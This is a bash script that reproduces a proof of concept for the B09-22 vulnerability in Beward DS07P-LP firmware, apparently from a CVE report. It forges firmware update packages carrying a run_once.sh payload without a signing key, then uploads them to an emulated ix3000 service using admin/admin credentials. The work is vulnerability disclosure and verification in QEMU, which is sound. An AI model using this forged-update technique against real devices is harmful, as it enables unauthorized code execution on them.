#!/usr/bin/env bash
# Reproduce the B09-22 PoC from the vendor ZIP: unpack -> fetch runtime -> build guest initramfs -> forge the
# packages -> boot qemu-system-arm -> upload them to the live vendor ix3000 -> collect the evidence.
#
# Usage (from the report directory, i.e. cve_reports/Beward/DS07P-LP__B09-22):
#   bash poc/emu/reproduce.sh <DS07P-LP_3.1.0.0.4.27.zip> <new work dir> [run dir]
# <new work dir> must not exist yet (nothing is deleted by this script).
# Requirements on the Tsinghua server: python3, curl, xz, dpkg-deb, node, qemu-system-arm, cpio
#   (conda env iotverify), ~/datasets/kernels/arm_virt/{vmlinuz-6.1.0-50-armmp,modules/*.ko},
#   outbound HTTPS for 5 pinned Debian armel packages.
# One QEMU VM at a time; the guest is reachable only through 127.0.0.1 (slirp restrict=on).
set -euo pipefail
export PATH="$HOME/.conda/envs/iotverify/bin:$PATH"
export PYTHONDONTWRITEBYTECODE=1
here=$(cd "$(dirname "$0")" && pwd)
poc=$(dirname "$here")
fw=$(realpath "$1")
W=$(realpath -m "$2")
O=$(realpath -m "${3:-$W/run}")
if [[ -e "$W" ]]; then echo "$W already exists, choose a new work dir" >&2; exit 2; fi
mkdir -p "$W/_work/udx" "$W/pkgs" "$W/pkg"
if pgrep -a qemu-system | grep -F -- "$W/" >/dev/null; then echo "a VM of $W is still running" >&2; exit 3; fi
PY=${PY:-python3}
echo '[1/6] vendor ZIP + .udx records -> _work/rootfs (sha256 of the ZIP must be 6fcea970...)'
sha256sum "$fw"
"$PY" - "$fw" "$W/_work/udx" <<'EOF'
import sys, zipfile, pathlib
z = zipfile.ZipFile(sys.argv[1])
out = pathlib.Path(sys.argv[2])
for i in z.infolist():
    name = pathlib.PurePosixPath(i.filename)
    assert not name.is_absolute() and '..' not in name.parts
    (out / name.name).write_bytes(z.read(i))
    print('  %10d  %s' % (i.file_size, i.filename))
EOF
(cd "$W" && "$PY" "$poc/unpack_udx.py" >unpack.log)
grep -c . "$W/unpack.log" >/dev/null
grep -E 'entries,' "$W/unpack.log"
echo '[2/6] Debian armel runtime (5 packages, pinned sha256)'
bash "$here/fetch_runtime.sh" "$W/pkgs" "$W/deb"
echo '[3/6] guest initramfs'
bash "$here/build_initramfs.sh" "$W/_work/rootfs" "$W/deb" "$W/guest.cpio"
echo '[4/6] forge the packages (no key, no vendor tool: header fields are cloned from part1.udx)'
P="$W/pkg"
like="$W/_work/udx/DS07P-LP_3.1.0.0.4.27_part1.udx"
recs=(--record "/tmp/b09_22_written_by_udx=$poc/payload/note.txt" --record "run_once.sh=$poc/payload/run_once.sh")
"$PY" "$poc/forge_udx.py" build --like "$like" --out "$P/poc.udx" "${recs[@]}"
"$PY" "$poc/forge_udx.py" build --like "$like" --out "$P/poc_bad_len.udx" "${recs[@]}" --declared-len 99999
"$PY" "$poc/forge_udx.py" build --like "$like" --out "$P/poc_bad_magic.udx" "${recs[@]}" --flip-magic
# `check` replays the device-side checks and exits 1 when a package is rejected (expected for the 2 controls)
"$PY" "$poc/forge_udx.py" check "$P"/poc.udx "$P"/poc_bad_len.udx "$P"/poc_bad_magic.udx || test $? = 1
echo '[5/6] boot one qemu-system-arm and run the PoC against the live vendor ix3000 (~55 s)'
"$PY" "$here/run_poc.py" --initrd "$W/guest.cpio" --out "$O" --poc "$P/poc.udx" --bad "$P/poc_bad_len.udx" \
    --bad-magic "$P/poc_bad_magic.udx" --user admin --pwd admin --pre-cmds "$here/guest_cmds.txt" |tail -n 8
echo '[6/6] done - raw evidence in the run dir (probes.txt, console.log, qemu.log, summary.json)'
ls -l "$O"
pgrep -a qemu-system | grep -F -- "$O/" || echo 'no QEMU process of this run is left'
